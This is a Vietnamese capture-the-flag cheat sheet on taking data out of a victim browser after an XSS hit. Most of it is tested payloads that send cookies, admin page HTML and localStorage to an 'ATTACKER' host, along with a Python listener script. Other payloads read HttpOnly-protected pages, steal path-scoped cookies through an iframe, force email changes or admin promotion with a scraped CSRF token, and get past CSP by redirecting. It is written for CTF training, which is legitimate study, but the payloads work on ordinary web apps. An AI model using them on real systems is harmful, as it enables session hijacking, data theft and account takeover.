# Lấy dữ liệu và hành động thay nạn nhân

Khi JavaScript của bạn đã chạy trên trình duyệt của bot, phần còn lại là **đưa flag về máy bạn**. Trang này gom các payload cho từng tình huống: flag trong cookie, flag trong trang admin, flag chỉ có khi tài khoản của bạn được nâng quyền.

> **Đã chạy thử** trên Chromium 156: máy nhận dữ liệu nằm ở origin khác với trang bị XSS (giống thực tế), trình duyệt có một cookie thường và một cookie `HttpOnly`. Script máy nhận chạy thử trên Python 3.12. Những dòng ghi "chưa thử" là ngoại lệ.

## Mục lục

- [Chuẩn bị máy nhận](#chuẩn-bị-máy-nhận)
- [Lấy cookie](#lấy-cookie)
- [Cookie HttpOnly: đọc trang thay vì đọc cookie](#cookie-httponly-đọc-trang-thay-vì-đọc-cookie)
- [Cookie chỉ gửi cho một đường dẫn](#cookie-chỉ-gửi-cho-một-đường-dẫn)
- [Bot không ra được Internet](#bot-không-ra-được-internet)
- [Gửi request thay admin](#gửi-request-thay-admin)
- [Payload blind XSS trọn gói](#payload-blind-xss-trọn-gói)
- [Khi CSP chặn gửi dữ liệu ra ngoài](#khi-csp-chặn-gửi-dữ-liệu-ra-ngoài)
- [Mẹo khi làm việc với bot](#mẹo-khi-làm-việc-với-bot)

## Chuẩn bị máy nhận

Bot chạy trên máy của ban tổ chức, nên máy nhận của bạn phải truy cập được từ Internet (hoặc từ mạng của bot). Các lựa chọn:

- Dịch vụ có sẵn: webhook.site, Burp Collaborator, interactsh. Nhanh, không cần cài gì.
- Máy chủ riêng (VPS) chạy script bên dưới, hoặc máy của bạn kèm một đường hầm như ngrok, cloudflared.

Script Python nhỏ in ra mọi request nhận được, cả GET lẫn POST:

```python
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import unquote

class Nhan(BaseHTTPRequestHandler):
    def do_GET(self):
        self.in_ra()

    def do_POST(self):
        self.in_ra()

    def in_ra(self):
        n = int(self.headers.get("Content-Length") or 0)
        than = self.rfile.read(n).decode("utf-8", "replace")
        print(self.command, unquote(self.path), than, flush=True)
        self.send_response(204)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()

HTTPServer(("0.0.0.0", 8000), Nhan).serve_forever()
```

Header `Access-Control-Allow-Origin: *` không bắt buộc để nhận dữ liệu, nhưng giúp bạn đọc được phản hồi nếu có lúc cần.

## Lấy cookie

Chọn một trong bốn cách (đều đã thử):

```html
<img src=x onerror="new Image().src='https://ATTACKER/?c='+encodeURIComponent(document.cookie)">

<script>fetch('https://ATTACKER/?c='+encodeURIComponent(btoa(document.cookie)))</script>

<script>navigator.sendBeacon('https://ATTACKER/', document.cookie)</script>

<script>location='https://ATTACKER/?c='+encodeURIComponent(document.cookie)</script>
```

| Cách | Đặc điểm |
|---|---|
| `new Image().src` | Request GET đơn giản, không dính CORS. Hay dùng nhất |
| `fetch` | Trình duyệt vẫn gửi request đi, chỉ chặn bạn đọc phản hồi (lỗi CORS trong Console là bình thường) |
| `navigator.sendBeacon` | Gửi POST, vẫn đi được kể cả khi trang đang đóng. Hợp với bot đóng trang nhanh |
| `location = ...` | Chuyển cả trang sang máy bạn. Đi được ngay cả khi CSP chặn ảnh và `fetch` |

Bọc dữ liệu bằng `encodeURIComponent`. Cookie và chuỗi base64 có thể chứa `;`, `+`, `/`, `=`, `&`, những ký tự làm hỏng tham số trong URL, hoặc bị máy nhận đổi `+` thành dấu cách.

## Cookie HttpOnly: đọc trang thay vì đọc cookie

Cookie có cờ `HttpOnly` **không xuất hiện trong `document.cookie`** (đã thử: chỉ cookie thường hiện ra). Nhưng mọi request mà mã của bạn gửi tới cùng tên miền vẫn tự kèm cookie đó. Vậy thay vì lấy cookie, hãy để bot đọc trang giúp bạn:

```html
<script>
fetch('/admin').then(r => r.text()).then(t =>
  fetch('https://ATTACKER/', {method: 'POST', mode: 'no-cors', body: t}));
</script>
```

Trang lớn quá thì chỉ gửi phần chứa flag:

```html
<img src=x onerror="fetch('/admin').then(r=>r.text()).then(t=>{new Image().src='https://ATTACKER/?f='+encodeURIComponent(t.match(/FLAG\{[^}]*\}/))})">
```

Không biết flag ở trang nào? Gửi trang chủ của admin về trước, đọc các liên kết trong đó, rồi gửi payload mới đọc tiếp trang cần thiết.

## Cookie chỉ gửi cho một đường dẫn

Cookie đặt kèm `Path=/admin` chỉ được trình duyệt đưa cho các trang dưới `/admin`. Trang bị XSS của bạn nằm ở `/search` thì `document.cookie` **không** có cookie đó (đã thử: chỉ thấy cookie thường). Cách lấy: mở `/admin` trong một iframe cùng origin, rồi đọc cookie **của iframe**:

```html
<script>
var f = document.createElement('iframe');
f.src = '/admin';
f.onload = () => fetch('https://ATTACKER/?d=' + encodeURIComponent(f.contentDocument.cookie));
document.body.appendChild(f);
</script>
```

Kết quả thử: nhận được `flag_admin=FLAG{...}; flag=FLAG{...}`, tức cả cookie riêng của `/admin` lẫn cookie thường. Iframe cùng origin nên trang mẹ được phép đọc `contentDocument`. Cách này cần trang `/admin` cho phép nhúng vào iframe, tức không gửi `X-Frame-Options: DENY` hay CSP `frame-ancestors 'none'`.

Trên mạng hay nhắc mẹo `history.pushState(0, '', '/admin')` rồi đọc `document.cookie`. Khi thử trên Chromium, mẹo này **không** cho ra cookie của `/admin`, nên đừng mất thời gian với nó.

## Bot không ra được Internet

Nhiều bài để bot trong mạng nội bộ, không gửi được request tới máy nhận của bạn. Khi đó hãy để bot **ghi flag vào chính ứng dụng**, ở chỗ bạn đọc được: bình luận, hồ sơ, tin nhắn gửi cho tài khoản của bạn.

```html
<script>
fetch('/admin').then(r => r.text()).then(t =>
  fetch('/api/binh-luan', {method: 'POST', body: t}));
</script>
```

Kết quả thử: nội dung trang admin, có flag, hiện ra ở trang xem bình luận. Request đi tới cùng origin nên không vướng CORS, cũng không vướng CSP `connect-src 'self'`.

Trước khi viết payload, tự đăng một bình luận bình thường rồi xem request trong Burp, chép đúng đường dẫn, định dạng thân (form, JSON) và token CSRF nếu có. Nên chọn chỗ chỉ bạn đọc được (hồ sơ riêng, tin nhắn cho bạn), để người chơi khác không nhặt được flag từ bình luận công khai.

## Gửi request thay admin

Nhiều bài không để flag ở trang admin mà yêu cầu **tài khoản của bạn** có quyền cao hơn. Bạn bắt bot gửi request nâng quyền hoặc đổi email thay bạn. Khi form có token CSRF, đọc token từ trang trước rồi mới gửi (đã thử):

```html
<script>
fetch('/my-account').then(r => r.text()).then(t => {
  const csrf = t.match(/name="csrf" value="(\w+)"/)[1];
  fetch('/my-account/change-email', {
    method: 'POST',
    body: new URLSearchParams({email: 'hacker@evil.test', csrf})
  });
});
</script>
```

`URLSearchParams` làm request được gửi với `Content-Type: application/x-www-form-urlencoded`, đúng như khi người dùng bấm nút trong form. Nếu ứng dụng dùng API JSON, đổi phần thân thành (mẫu minh hoạ, chưa thử):

```js
fetch('/api/users/promote', {
  method: 'POST',
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({username: 'ten_cua_ban', role: 'admin'})
});
```

Request cùng origin được đặt header tuỳ ý, nên không vướng giới hạn nào. Tên đường dẫn và tham số ở trên chỉ là ví dụ, hãy lấy đúng tên từ ứng dụng thật.

## Payload blind XSS trọn gói

Khi payload nằm ở chỗ bạn không nhìn thấy (trang quản trị, hệ thống ticket), hãy gửi về càng nhiều thông tin càng tốt ngay lần đầu (đã thử):

```html
<script>
(async () => {
  const d = {url: location.href, cookie: document.cookie, html: document.documentElement.outerHTML};
  try { d.admin = await (await fetch('/admin')).text(); } catch (e) {}
  fetch('https://ATTACKER/', {method: 'POST', mode: 'no-cors', body: JSON.stringify(d)});
})();
</script>
```

Bạn nhận được địa chỉ trang bot đang mở (cho biết tên miền nội bộ, đường dẫn trang quản trị), cookie đọc được, toàn bộ HTML của trang và nội dung `/admin`. Dùng `fetch` thay vì `sendBeacon` ở đây vì `sendBeacon` giới hạn khoảng 64 KB dữ liệu.

Muốn lấy dữ liệu khác, chỉ cần thêm trường vào `d`, ví dụ `JSON.stringify(localStorage)` khi ứng dụng lưu token trong `localStorage`.

## Khi CSP chặn gửi dữ liệu ra ngoài

Với CSP `default-src 'self'` (kèm `script-src 'unsafe-inline'` để script chạy được), kết quả kiểm thử: `fetch` và `new Image()` tới tên miền khác đều bị chặn, nhưng **chuyển trang vẫn đi được**:

```html
<img src=x onerror="location='https://ATTACKER/?d='+encodeURIComponent(document.cookie)">
```

Khi cần gửi nội dung một trang, đọc trang trước (cùng origin nên `fetch` được phép), rồi mới chuyển hướng kèm dữ liệu. URL quá dài có thể bị cắt, nên chỉ gửi phần chứa flag. Thêm các cách khác khi script bị chặn hoàn toàn nằm trong [Vượt CSP](CSP.md#script-bị-chặn-hoàn-toàn-dangling-markup).

## Mẹo khi làm việc với bot

- **Đọc kỹ mô tả bot:** bot mở URL nào (thường là `http://localhost:3000` hay `http://web:8080` trong mạng nội bộ), cookie gắn với tên miền nào. Cookie chỉ được gửi kèm request tới đúng tên miền đó, nên link bạn gửi phải trỏ tới đúng tên miền bot dùng, không phải tên miền công khai bạn đang truy cập.
- **Dùng đường dẫn tương đối** (`fetch('/admin')`) để không phải đoán tên miền nội bộ.
- **Bot thường đóng trang sau vài giây.** Payload nên gửi dữ liệu ngay, tránh chuỗi `await` dài. `sendBeacon` và `location` là hai cách ít bị mất dữ liệu nhất khi trang đóng.
- **Bỏ `alert` khỏi payload cuối cùng.** Hộp thoại có thể làm bot treo, và mã đứng sau `alert` không bao giờ được chạy.
- **Mã hoá payload khi đặt trong URL:** `#`, `&`, `+`, dấu cách đều phải mã hoá. Cách an toàn: tạo link bằng `encodeURIComponent(payload)` trong Console.
- **Thử trên trình duyệt của bạn trước:** mở chính đường link định gửi cho bot, đặt một cookie giả bằng `document.cookie="flag=thu"` trong Console, xem máy nhận có nhận được không. Lỗi trên máy bạn thì chắc chắn bot cũng lỗi.
- **Không thấy bot ghé thăm:** gửi `<img src="https://ATTACKER/ping">`, không cần JavaScript. Có request đến thì bot đã mở trang. Header `User-Agent` của request còn cho biết bot dùng trình duyệt gì.
